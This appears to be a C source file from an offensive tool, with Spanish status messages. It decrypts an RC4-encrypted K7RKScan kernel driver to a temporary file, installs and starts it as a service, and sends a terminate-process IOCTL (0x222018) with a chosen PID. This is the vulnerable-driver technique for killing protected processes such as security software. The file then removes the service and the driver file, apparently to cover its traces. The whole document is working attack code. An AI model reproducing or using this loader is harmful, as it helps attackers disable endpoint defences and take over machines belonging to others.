#include "K7RKScan.h"

#include <stdio.h>
#include <stdlib.h>

static const WCHAR K7ServiceName[] = L"K7RKScan";
static const WCHAR K7DeviceName[]  = L"\\\\.\\DosK7RKScnDrv";

#define K7IoctlTerminateProcess 0x222018u
#define K7ServiceAttempts       50u

static void DriverCleanup( SC_HANDLE Scm, SC_HANDLE Service, const WCHAR* TempPath )
{
    SERVICE_STATUS_PROCESS Status = { 0 };
    SERVICE_STATUS         Stop   = { 0 };
    DWORD                  Needed;
    DWORD                  Attempt;

    if ( Service != NULL )
    {
        ControlService( Service, SERVICE_CONTROL_STOP, &Stop );
        for ( Attempt = 0; Attempt < K7ServiceAttempts; Attempt++ )
        {
            QueryServiceStatusEx( Service, SC_STATUS_PROCESS_INFO,
                                  ( BYTE* ) &Status, sizeof( Status ), &Needed );

            if ( Status.dwCurrentState == SERVICE_STOPPED )
            {
                break;
            }
            Sleep( 100 );
        }

        DeleteService( Service );
        CloseServiceHandle( Service );
    }

    if ( Scm != NULL )
    {
        CloseServiceHandle( Scm );
    }

    DeleteFileW( TempPath );
}

void DriverUnload( const WCHAR* TempPath )
{
    SC_HANDLE Scm;
    SC_HANDLE Service = NULL;

    Scm = OpenSCManagerW( NULL, NULL, SC_MANAGER_CONNECT );
    if ( Scm != NULL )
    {
        Service = OpenServiceW( Scm, K7ServiceName,
                                SERVICE_QUERY_STATUS | SERVICE_STOP | DELETE );
    }

    DriverCleanup( Scm, Service, TempPath );
}

BOOL DriverLoad( const WCHAR* SourcePath, const WCHAR* TempPath,
                 const BYTE* Key, DWORD KeySize )
{
    LARGE_INTEGER SourceSize = { 0 };
    HANDLE        Source     = INVALID_HANDLE_VALUE;
    HANDLE        Temp       = INVALID_HANDLE_VALUE;
    SC_HANDLE     Scm        = NULL;
    SC_HANDLE     Service    = NULL;
    BYTE*         Buffer     = NULL;
    DWORD         Size;
    DWORD         Done;

    Source = CreateFileW( SourcePath, GENERIC_READ, FILE_SHARE_READ, NULL,
                          OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL );
    GetFileSizeEx( Source, &SourceSize );
    Size   = ( DWORD ) SourceSize.QuadPart;
    Buffer = ( BYTE* ) malloc( Size );
    if ( Buffer == NULL ||
         ReadFile( Source, Buffer, Size, &Done, NULL ) == FALSE || Done != Size )
    {
        printf( "[-] No se pudo leer el driver cifrado.\n" );
        goto JBClean;
    }
    CloseHandle( Source );
    Source = INVALID_HANDLE_VALUE;

    Rc4Crypt( Buffer, Size, Key, KeySize );
    Temp = CreateFileW( TempPath, GENERIC_WRITE, 0, NULL,
                        CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL );
    if ( Temp == INVALID_HANDLE_VALUE ||
         WriteFile( Temp, Buffer, Size, &Done, NULL ) == FALSE || Done != Size )
    {
        printf( "[-] No se pudo escribir %ls (%lu).\n", TempPath, GetLastError() );
        goto JBClean;
    }
    CloseHandle( Temp );
    Temp = INVALID_HANDLE_VALUE;

    Scm = OpenSCManagerW( NULL, NULL, SC_MANAGER_CREATE_SERVICE );
    if ( Scm == NULL )
    {
        printf( "[-] OpenSCManagerW fallo (%lu).\n", GetLastError() );
        goto JBClean;
    }

    Service = CreateServiceW( Scm, K7ServiceName, K7ServiceName,
                              SERVICE_QUERY_STATUS | SERVICE_START | SERVICE_STOP | DELETE,
                              SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
                              SERVICE_ERROR_NORMAL, TempPath, NULL, NULL, NULL, NULL, NULL );
    if ( Service == NULL )
    {
        printf( "[-] CreateServiceW fallo (%lu).\n", GetLastError() );
        goto JBClean;
    }

    if ( StartServiceW( Service, 0, NULL ) == FALSE )
    {
        printf( "[-] StartServiceW fallo (%lu).\n", GetLastError() );
        goto JBClean;
    }

    CloseServiceHandle( Service );
    CloseServiceHandle( Scm );
    free( Buffer );
    return TRUE;

JBClean:
    if ( Source != INVALID_HANDLE_VALUE )
    {
        CloseHandle( Source );
    }
    if ( Temp != INVALID_HANDLE_VALUE )
    {
        CloseHandle( Temp );
    }

    DriverCleanup( Scm, Service, TempPath );
    free( Buffer );
    return FALSE;
}

HANDLE DriverOpen( void )
{
    HANDLE Device;
    DWORD  Error = ERROR_SUCCESS;
    DWORD  Attempt;

    for ( Attempt = 0; Attempt < K7ServiceAttempts; Attempt++ )
    {
        Device = CreateFileW( K7DeviceName, GENERIC_READ | GENERIC_WRITE,
                              FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                              OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL );
        if ( Device != INVALID_HANDLE_VALUE )
        {
            return Device;
        }

        Error = GetLastError();
        Sleep( 100 );
    }

    printf( "[-] No se pudo abrir el dispositivo (%lu).\n", Error );
    return INVALID_HANDLE_VALUE;
}

void DriverSendPid( HANDLE Device, DWORD Pid )
{
    DWORD IoPid = Pid;
    DWORD Done;

    if ( DeviceIoControl( Device, K7IoctlTerminateProcess,
                          &IoPid, sizeof( IoPid ), &IoPid, sizeof( IoPid ),
                          &Done, NULL ) == FALSE )
    {
        printf( "[-] IOCTL fallo para PID %lu (%lu).\n", Pid, GetLastError() );
        return;
    }

    printf( "[+] IOCTL enviado al PID %lu.\n", Pid );
}
